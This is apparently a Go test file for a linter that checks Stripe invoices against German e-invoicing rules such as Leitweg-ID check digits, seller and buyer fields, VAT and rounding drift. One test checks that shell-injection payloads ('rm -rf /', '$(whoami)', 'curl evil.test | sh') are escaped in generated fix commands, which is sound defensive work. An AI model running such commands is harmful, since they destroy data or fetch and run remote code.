package lint

import (
	"fmt"
	"os"
	"strings"
	"testing"
)

func i64(v int64) *int64 { return &v }

func makeLeitweg(grob, fein string) string {
	rem := mod97Alnum(grob + fein + "00")
	check := 98 - rem
	return fmt.Sprintf("%s-%s-%02d", grob, fein, check)
}

func cleanInvoice() *StripeInvoice {
	return &StripeInvoice{
		ID:            "in_clean_1",
		Number:        "INV-2026-001",
		Currency:      "eur",
		Created:       1775001600,
		PeriodEnd:     1777593600,
		Paid:          true,
		Subtotal:      i64(10000),
		Tax:           i64(1900),
		Total:         11900,
		CustomerRaw:   []byte(`"cus_clean_1"`),
		CustomerName:  "Musterfirma GmbH",
		CustomerEmail: "ap@muster.de",
		CustomerAddress: &Address{
			Line1:      "Friedrichstr. 1",
			City:       "Berlin",
			PostalCode: "10117",
			Country:    "DE",
		},
		Metadata: map[string]string{
			"zh_buyer_ref": "04011000-1234512345-06",
		},
		TotalTaxAmounts: []TaxAmount{
			{Amount: 1900, Inclusive: false, TaxRate: TaxRateRef{Expanded: &TaxRate{Percentage: 19}}},
		},
		Lines: LinesWrapper{
			Data: []InvoiceLine{
				{
					ID:       "il_1",
					Amount:   10000,
					Quantity: 1,
					Period:   &Period{Start: 1775001600, End: 1777593600},
					Price:    &Price{ID: "price_1", UnitAmount: 10000, TaxBehavior: "exclusive"},
				},
			},
		},
		SellerProfile: &SellerProfile{
			LegalName:   "Seller GmbH",
			Street:      "Hauptstr. 1",
			City:        "Berlin",
			PostalCode:  "10115",
			ContactName: "Max Mustermann",
			Phone:       "+49 30 901820",
			Email:       "billing@seller.de",
			IBAN:        "DE89370400440532013000",
			VATID:       "DE123456789",
			Country:     "DE",
		},
	}
}

func hasRule(rep *Report, ruleID string) bool {
	for _, f := range rep.Findings {
		if f.RuleID == ruleID {
			return true
		}
	}
	return false
}

func TestValidateLeitwegID(t *testing.T) {
	alnumValid := makeLeitweg("04011000", "ABC123xyz")
	valid := []string{
		"04011000-45",
		"04011000-12345-03",
		"04011000-1234512345-06",
		"  " + alnumValid + "  ",
	}
	for _, id := range valid {
		if err := ValidateLeitwegID(id); err != nil {
			t.Errorf("expected %q to be valid, got %v", id, err)
		}
	}

	invalid := []string{
		"",
		"04011000-1234512345-10", // wrong check digit
		"1-123-00",               // too short grobadresse
		"04011000-12345",         // missing check digit
		"04011000-ABC*1-00",      // invalid character in shape
	}
	for _, id := range invalid {
		if err := ValidateLeitwegID(id); err == nil {
			t.Errorf("expected %q to fail validation", id)
		}
	}

	if got := mod97Alnum("04011000-00"); got != -1 {
		t.Errorf("expected -1 for non-alphanumeric input, got %d", got)
	}
}

func TestCheckJSONErrors(t *testing.T) {
	if _, err := CheckJSON([]byte(`{not-json`)); err == nil {
		t.Fatalf("expected error on malformed JSON")
	}
}

func TestCheckInvoiceReadyAndAllRules(t *testing.T) {
	t.Run("clean_ready_invoice", func(t *testing.T) {
		rep := CheckInvoice(cleanInvoice())
		if !rep.Ready || rep.ErrorCount != 0 || rep.WarningCount != 0 {
			t.Fatalf("expected zero findings on clean invoice, got %+v", rep)
		}
		if rep.BuyerRefSource != "invoice.metadata.zh_buyer_ref" {
			t.Errorf("unexpected BuyerRefSource: %q", rep.BuyerRefSource)
		}
	})

	t.Run("expanded_customer_fields_use_invoice_settings_and_reject_metadata_only", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Metadata = nil
		inv.CustomerName = ""
		inv.CustomerEmail = ""
		inv.CustomerAddress = nil
		inv.CustomerTaxIDs = nil
		inv.CustomerRaw = []byte(`{
			"id": "cus_expanded_9",
			"name": "Expanded Buyer AG",
			"email": "ap@expanded.de",
			"address": {"line1": "Ring 2", "city": "Munich", "postal_code": "80331", "country": "DE"},
			"invoice_settings": {"custom_fields": [{"name": "PO", "value": "PO-EXP-42"}]},
			"tax_ids": {"data": [{"type": "eu_vat", "value": "DE111222333"}]}
		}`)
		rep := CheckInvoice(inv)
		if !rep.Ready {
			t.Fatalf("expected ready invoice via expanded customer invoice_settings, got %+v", rep.Findings)
		}
		if rep.CustomerID != "cus_expanded_9" || rep.BuyerRef != "PO-EXP-42" || rep.BuyerRefSource != "customer.invoice_settings.custom_fields.po" {
			t.Errorf("unexpected customer fallback fields: %+v", rep)
		}

		// Metadata-only on customer must NOT pass readiness and must give migration hint!
		invMeta := cleanInvoice()
		invMeta.Metadata = nil
		invMeta.CustomerRaw = []byte(`{"id":"cus_m9","metadata":{"zh_buyer_ref":"PO-OLD"}}`)
		repMeta := CheckInvoice(invMeta)
		if repMeta.Ready || !hasRule(repMeta, "BR-DE-15") {
			t.Fatalf("expected BR-DE-15 on customer.metadata-only ref, got %+v", repMeta.Findings)
		}
		if !strings.Contains(repMeta.Findings[0].Message, "zughook-link tag") {
			t.Errorf("expected migration hint mentioning zughook-link tag, got %q", repMeta.Findings[0].Message)
		}
	})

	t.Run("malformed_customer_raw_falls_back_cleanly", func(t *testing.T) {
		inv := cleanInvoice()
		inv.CustomerRaw = []byte(`12345`)
		rep := CheckInvoice(inv)
		if rep.CustomerID != "" || !rep.Ready {
			t.Fatalf("expected empty customer ID and ready report, got %+v", rep)
		}
	})

	t.Run("buyer_ref_custom_fields_and_invalid_leitweg", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Metadata = nil
		inv.CustomFields = []CustomField{
			{Name: "Other", Value: "ignore"},
			{Name: "Bestellnummer", Value: "04011000-1234512345-99"}, // invalid check digit
		}
		rep := CheckInvoice(inv)
		if rep.Ready || !hasRule(rep, "BR-DE-15") {
			t.Fatalf("expected BR-DE-15 for bad Leitweg-ID in custom_fields, got %+v", rep.Findings)
		}
		if rep.BuyerRefSource != "invoice.custom_fields.bestellnummer" {
			t.Errorf("expected source invoice.custom_fields.bestellnummer, got %q", rep.BuyerRefSource)
		}
	})

	t.Run("missing_br01_br02_br05_bt72", func(t *testing.T) {
		inv := cleanInvoice()
		inv.ID = ""
		inv.Number = ""
		inv.Created = 0
		inv.PeriodEnd = 0
		inv.Lines.Data[0].Period = nil
		inv.Currency = "eu"
		inv.StatusTransitions = nil
		rep := CheckInvoice(inv)
		for _, r := range []string{"BR-01", "BR-02", "BR-05", "BT-72"} {
			if !hasRule(rep, r) {
				t.Errorf("expected rule %s, findings=%+v", r, rep.Findings)
			}
		}
	})

	t.Run("br02_finalized_at_fallback", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Created = 0
		inv.PeriodEnd = 0
		inv.StatusTransitions = &StatusTransitions{FinalizedAt: 1775001600}
		rep := CheckInvoice(inv)
		if hasRule(rep, "BR-02") || hasRule(rep, "BT-72") {
			t.Fatalf("did not expect BR-02/BT-72 with finalized_at set, got %+v", rep.Findings)
		}
	})

	t.Run("br_de_1_unpaid_missing_iban_vs_paid", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Paid = false
		inv.SellerProfile.IBAN = ""
		rep := CheckInvoice(inv)
		if !hasRule(rep, "BR-DE-1") {
			t.Fatalf("expected BR-DE-1 on unpaid invoice missing IBAN")
		}
		inv.Paid = true
		repPaid := CheckInvoice(inv)
		if hasRule(repPaid, "BR-DE-1") {
			t.Fatalf("did not expect BR-DE-1 when Paid=true")
		}
	})

	t.Run("br_de_2_missing_fields_and_nil_profile", func(t *testing.T) {
		inv := cleanInvoice()
		inv.SellerProfile.ContactName = ""
		inv.SellerProfile.Phone = ""
		inv.SellerProfile.Email = ""
		rep := CheckInvoice(inv)
		if !hasRule(rep, "BR-DE-2") || rep.ErrorCount == 0 {
			t.Fatalf("expected BR-DE-2 error for incomplete seller_profile")
		}

		inv2 := cleanInvoice()
		inv2.SellerProfile = nil
		rep2 := CheckInvoice(inv2)
		if !hasRule(rep2, "BR-DE-2") || rep2.WarningCount == 0 || !rep2.Ready {
			t.Fatalf("expected BR-DE-2 warning only for nil seller_profile, got %+v", rep2)
		}
	})

	t.Run("buyer_fields_brde21_br08_br10_br16", func(t *testing.T) {
		inv := cleanInvoice()
		inv.CustomerEmail = ""
		inv.CustomerName = ""
		inv.CustomerAddress = &Address{Country: "DEU", City: "", PostalCode: ""}
		inv.Lines.Data = nil
		rep := CheckInvoice(inv)
		for _, r := range []string{"BR-DE-21", "BR-08", "BR-10", "BR-10-POST", "BR-16"} {
			if !hasRule(rep, r) {
				t.Errorf("expected rule %s, findings=%+v", r, rep.Findings)
			}
		}
	})

	t.Run("bg26_period_edge_cases", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Lines.Data = []InvoiceLine{
			{ID: "il_pror_miss", Proration: true, Amount: 500, Period: nil},
			{ID: "il_pror_inv", Proration: true, Amount: 500, Period: &Period{Start: 200, End: 100}},
			{ID: "il_norm_inv", Proration: false, Amount: 500, Period: &Period{Start: 200, End: 100}},
		}
		rep := CheckInvoice(inv)
		var count int
		for _, f := range rep.Findings {
			if f.RuleID == "BG-26" {
				count++
			}
		}
		if count != 3 {
			t.Fatalf("expected 3 BG-26 findings, got %d (%+v)", count, rep.Findings)
		}
	})

	t.Run("vat_validation_and_eu_vat_only_rule", func(t *testing.T) {
		inv := cleanInvoice()
		inv.Metadata["zh_vat_id"] = "INVALID!"
		rep := CheckInvoice(inv)
		if !hasRule(rep, "BT-48") {
			t.Fatalf("expected BT-48 error on invalid invoice.metadata.zh_vat_id, got %+v", rep.Findings)
		}

		// us_ein alone must NOT satisfy EU reverse-charge BT-48; mixed list must pick eu_vat.
		inv2 := cleanInvoice()
		inv2.Metadata = map[string]string{"zh_buyer_ref": "PO-EU"}
		inv2.Tax = i64(0)
		inv2.Total = 10000
		inv2.TotalTaxAmounts = nil
		inv2.CustomerAddress.Country = "FR"
		inv2.CustomerTaxIDs = []TaxID{{Type: "us_ein", Value: "94-1234567"}}
		rep2 := CheckInvoice(inv2)
		if !hasRule(rep2, "BR-AE-02") {
			t.Fatalf("expected BR-AE-02 when only us_ein present, got %+v", rep2.Findings)
		}

		inv2.CustomerTaxIDs = append(inv2.CustomerTaxIDs, TaxID{Type: "eu_vat", Value: "FR40303265045"})
		rep3 := CheckInvoice(inv2)
		if !rep3.Ready {
			t.Fatalf("expected Ready when eu_vat present in mixed list, got %+v", rep3.Findings)
		}
	})

	t.Run("rounding_drift_branches", func(t *testing.T) {
		// Nil Tax sums from TotalTaxAmounts; inclusive with mixed exclusive line + discount + line TaxRates override.
		inv := cleanInvoice()
		inv.Tax = nil
		inv.Subtotal = i64(10000)
		inv.Total = 10000
		inv.TotalTaxAmounts = []TaxAmount{
			{Amount: 1597, Inclusive: true, TaxRate: TaxRateRef{Expanded: &TaxRate{Percentage: 19}}},
		}
		inv.TotalDiscountAmounts = []DiscountAmount{{Amount: 100}}
		inv.Lines.Data = []InvoiceLine{
			{ID: "l1", Amount: 5000, Quantity: 1, Price: &Price{UnitAmount: 5000, TaxBehavior: "exclusive"}},
			{ID: "l2", Amount: 5100, Quantity: 1, TaxRates: []TaxRate{{Percentage: 19}}, Price: &Price{UnitAmount: 5100, TaxBehavior: "inclusive"}},
		}
		drift := detectRoundingDrift(inv)
		if drift == 0 {
			t.Errorf("expected non-zero drift on mismatched mixed total")
		}

		// Zero drift exact inclusive invoice (gross 11900, tax 1900, net 10000).
		invZero := cleanInvoice()
		invZero.TotalTaxAmounts = []TaxAmount{{Amount: 1900, Inclusive: true, TaxRate: TaxRateRef{Expanded: &TaxRate{Percentage: 19}}}}
		invZero.Lines.Data[0].Amount = 11900
		invZero.Lines.Data[0].Price.TaxBehavior = "inclusive"
		if got := detectRoundingDrift(invZero); got != 0 {
			t.Errorf("expected zero drift, got %d", got)
		}

		if got := roundDivHalfUp(-15, 10); got != -2 {
			t.Errorf("expected -2 for negative half-up, got %d", got)
		}
		if got := roundDivHalfUp(10, 0); got != 0 {
			t.Errorf("expected 0 when denominator <= 0, got %d", got)
		}
	})
}

func TestCheckFixtures(t *testing.T) {
	t.Run("proration_broken_blocks_with_bg26_and_brde15", func(t *testing.T) {
		raw, err := os.ReadFile("../../testdata/stripe_proration_broken.json")
		if err != nil {
			t.Fatal(err)
		}
		rep, err := CheckJSON(raw)
		if err != nil {
			t.Fatal(err)
		}
		if rep.Ready {
			t.Fatalf("expected Ready=false for broken proration fixture")
		}
		var sawBG26, sawBRDE15, sawBR27 bool
		for _, f := range rep.Findings {
			switch f.RuleID {
			case "BG-26":
				sawBG26 = true
			case "BR-DE-15":
				sawBRDE15 = true
				if !strings.Contains(f.FixCommand, "cus_ProrationCorp88") {
					t.Errorf("expected fix command with customer id, got %q", f.FixCommand)
				}
			case "BR-27":
				sawBR27 = true
			}
		}
		if !sawBG26 || !sawBRDE15 || !sawBR27 {
			t.Fatalf("expected BG-26=%v BR-DE-15=%v BR-27=%v; findings=%+v", sawBG26, sawBRDE15, sawBR27, rep.Findings)
		}
	})

	t.Run("missing_leitweg_contact_blocks_with_brde2_brde15_brde21", func(t *testing.T) {
		raw, err := os.ReadFile("../../testdata/stripe_missing_leitweg_contact.json")
		if err != nil {
			t.Fatal(err)
		}
		rep, err := CheckJSON(raw)
		if err != nil {
			t.Fatal(err)
		}
		if rep.Ready {
			t.Fatalf("expected Ready=false")
		}
		seen := map[string]bool{}
		for _, f := range rep.Findings {
			seen[f.RuleID] = true
		}
		for _, req := range []string{"BR-DE-15", "BR-DE-2", "BR-DE-21", "BR-10-POST"} {
			if !seen[req] {
				t.Errorf("missing expected rule %s in %+v", req, rep.Findings)
			}
		}
	})

	t.Run("br_co_15_drift_flags_warning_and_is_ready", func(t *testing.T) {
		raw, err := os.ReadFile("../../testdata/stripe_br_co_15_drift.json")
		if err != nil {
			t.Fatal(err)
		}
		rep, err := CheckJSON(raw)
		if err != nil {
			t.Fatal(err)
		}
		if !rep.Ready {
			t.Fatalf("expected Ready=true (only warnings), got errors: %+v", rep.Findings)
		}
		if !hasRule(rep, "BR-CO-15") {
			t.Fatalf("expected BR-CO-15 drift warning; findings=%+v", rep.Findings)
		}
	})
}

func TestReverseChargeRequiresVAT(t *testing.T) {
	raw := []byte(`{
		"id": "in_rc1",
		"number": "INV-RC-1",
		"currency": "eur",
		"created": 1775001600,
		"period_end": 1777593600,
		"total": 10000,
		"tax": 0,
		"customer": "cus_fr1",
		"customer_name": "Paris Tech SAS",
		"customer_email": "ap@paristech.fr",
		"customer_address": {"line1": "10 Rue de Rivoli", "city": "Paris", "postal_code": "75001", "country": "FR"},
		"metadata": {"zh_buyer_ref": "PO-FR-99"},
		"lines": {"data": [{"id": "il_1", "amount": 10000, "quantity": 1}]}
	}`)
	rep, err := CheckJSON(raw)
	if err != nil {
		t.Fatal(err)
	}
	if rep.Ready || !hasRule(rep, "BR-AE-02") {
		t.Fatalf("expected BR-AE-02 blocking error, got %+v", rep.Findings)
	}
}

func TestFixCommandShellInjectionHardening(t *testing.T) {
	inv := cleanInvoice()
	inv.Metadata = nil
	inv.CustomerEmail = ""
	inv.CustomerAddress.Country = "FR"
	inv.Tax = i64(0)
	inv.TotalTaxAmounts = nil
	inv.CustomerRaw = []byte(`{
		"id": "cus_evil; $(touch /tmp/pwned)",
		"metadata": {
			"zh_buyer_ref": "PO' $(whoami) ` + "`id`" + `; rm -rf /",
			"zh_vat_id": "FR123; curl evil.test | sh"
		}
	}`)
	rep := CheckInvoice(inv)
	for _, f := range rep.Findings {
		if f.FixCommand == "" {
			continue
		}
		if strings.Contains(f.FixCommand, "cus_evil") || strings.Contains(f.FixCommand, "touch /tmp/pwned") {
			t.Fatalf("unsafe customer id leaked into FixCommand: %q", f.FixCommand)
		}
		if !strings.Contains(f.FixCommand, "cus_xxx") {
			t.Fatalf("expected invalid customer id to fall back to cus_xxx in %q", f.FixCommand)
		}
		if f.RuleID == "BR-DE-15" {
			want := `zughook-link tag --customer cus_xxx --buyer-ref 'PO'\'' $(whoami) ` + "`id`" + `; rm -rf /'`
			if f.FixCommand != want {
				t.Fatalf("BR-DE-15 FixCommand mismatch:\ngot:  %q\nwant: %q", f.FixCommand, want)
			}
		}
		if f.RuleID == "BR-AE-02" {
			want := `zughook-link tag --customer cus_xxx --vat-id 'FR123;CURLEVIL.TEST|SH'`
			if f.FixCommand != want {
				t.Fatalf("BR-AE-02 FixCommand mismatch:\ngot:  %q\nwant: %q", f.FixCommand, want)
			}
		}
	}
}

func TestNIT620LinesHasMoreAndISO4217Lint(t *testing.T) {
	inv := cleanInvoice()
	inv.Lines.HasMore = true
	rep := CheckInvoice(inv)
	if rep.Ready || !hasRule(rep, "STRIPE-LINES-TRUNCATED") {
		t.Fatalf("expected STRIPE-LINES-TRUNCATED blocking error, got ready=%v findings=%+v", rep.Ready, rep.Findings)
	}

	invBadCur := cleanInvoice()
	invBadCur.Currency = "ZZZ"
	repCur := CheckInvoice(invBadCur)
	if repCur.Ready || !hasRule(repCur, "BR-05") {
		t.Fatalf("expected BR-05 blocking error for ZZZ currency, got ready=%v findings=%+v", repCur.Ready, repCur.Findings)
	}

	invJPY := cleanInvoice()
	invJPY.Currency = "jpy"
	repJPY := CheckInvoice(invJPY)
	if !repJPY.Ready {
		t.Fatalf("expected jpy to be valid ISO-4217 currency, got findings=%+v", repJPY.Findings)
	}
}

func TestEmptyTaxesSliceNoPanic(t *testing.T) {
	raw := []byte(`{
		"id": "in_empty_taxes",
		"number": "INV-EMPTY-TAX",
		"currency": "eur",
		"created": 1775001600,
		"period_end": 1777593600,
		"paid": true,
		"subtotal": 10000,
		"tax": 1900,
		"total": 11900,
		"customer_name": "Buyer GmbH",
		"customer_email": "ap@buyer.de",
		"customer_address": {"line1": "Ring 1", "city": "Berlin", "postal_code": "10115", "country": "DE"},
		"metadata": {"zh_buyer_ref": "PO-TAX-EMPTY"},
		"lines": {"data": [{"id": "il_1", "description": "Seat", "amount": 10000, "quantity": 1, "pricing": {"unit_amount_decimal": "10000"}, "taxes": [], "tax_amounts": [{"amount": 1900, "inclusive": false, "tax_rate": {"percentage": 19}}]}]}
	}`)
	if _, err := CheckJSON(raw); err != nil {
		t.Fatalf("CheckJSON panicked or failed on empty taxes slice: %v", err)
	}
}

func TestBasilInclusiveInvoiceLevelDiscountNoDoubleDeduction(t *testing.T) {
	raw := []byte(`{
		"id": "in_basil_incl_disc",
		"number": "INV-BASIL-DISC",
		"currency": "eur",
		"created": 1775001600,
		"period_end": 1777593600,
		"paid": true,
		"subtotal": 11900,
		"total_discount_amounts": [{"amount": 5950}],
		"total_taxes": [{
			"amount": 950,
			"taxable_amount": 5000,
			"tax_behavior": "inclusive",
			"tax_rate_details": {"tax_rate": "txr_de19"}
		}],
		"total": 5950,
		"customer_name": "Buyer GmbH",
		"customer_email": "ap@buyer.de",
		"customer_address": {"line1": "Ring 1", "city": "Berlin", "postal_code": "10115", "country": "DE"},
		"metadata": {"zh_buyer_ref": "PO-BASIL-DISC"},
		"lines": {
			"data": [{
				"id": "il_1",
				"description": "Pro Plan",
				"amount": 11900,
				"quantity": 1,
				"pricing": {"unit_amount_decimal": "11900"},
				"taxes": [{
					"amount": 950,
					"taxable_amount": 5000,
					"tax_behavior": "inclusive",
					"tax_rate_details": {"tax_rate": "txr_de19"}
				}],
				"tax_amounts": [{
					"amount": 950,
					"inclusive": true,
					"taxable_amount": 5000,
					"tax_rate": {"id": "txr_de19", "percentage": 19}
				}]
			}]
		}
	}`)
	rep, err := CheckJSON(raw)
	if err != nil {
		t.Fatalf("CheckJSON failed: %v", err)
	}
	if hasRule(rep, "BR-CO-16-DRIFT") || hasRule(rep, "BR-CO-15") {
		t.Fatalf("unexpected BR-CO-15/BR-CO-16-DRIFT on Basil inclusive invoice-level discount: %+v", rep.Findings)
	}
}
